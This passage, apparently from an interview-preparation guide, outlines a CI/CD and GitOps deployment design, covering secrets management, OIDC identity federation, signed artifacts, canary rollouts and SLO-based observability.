- DB migrations via Flyway/Liquibase as a pre-sync Job, expand/contract only.
- Config per environment in values files; secrets from Key Vault/Secrets Manager via External Secrets Operator or the CSI driver, accessed with workload identity.
- Feature flags to decouple release from deploy.

**7. Identity and security**
- CI → cloud: OIDC (GitHub) / workload identity federation (Azure DevOps), role per environment, `sub` scoped to repo + environment.
- CI has no cluster credentials in GitOps; ArgoCD pulls.
- Pinned actions/plugins by SHA, ephemeral runners, least-privilege `GITHUB_TOKEN`.

**8. Observability and feedback**
- Deployment events annotated in Grafana; DORA metrics collected from pipeline and Git data.
- Alerts tied to SLOs; error budget policy can freeze risky deploys.
- Notifications to the owning team's channel with links to the run, diff and dashboards.

```
dev pushes ─► PR checks (lint, test, SAST, SCA, secret, build, scan, contract)
          └─► merge ─► build once ─► SBOM + sign + provenance ─► registry (digest)
                                     └─► GitOps repo: dev ─► ArgoCD ─► dev cluster ─► smoke/DAST
                                                       └─► PR: staging ─► perf/E2E
                                                           └─► PR + approval: prod ─► Argo Rollouts canary
                                                                                     └─► SLO analysis ─► promote / auto-rollback
```

> **Follow-up trap:** "What's the single most important property of this design?" The artifact that reaches production is provably the one that was tested: built once, referenced by digest, signed by the trusted workflow, and verified at admission. Everything else (speed, approvals, canaries) builds on that.
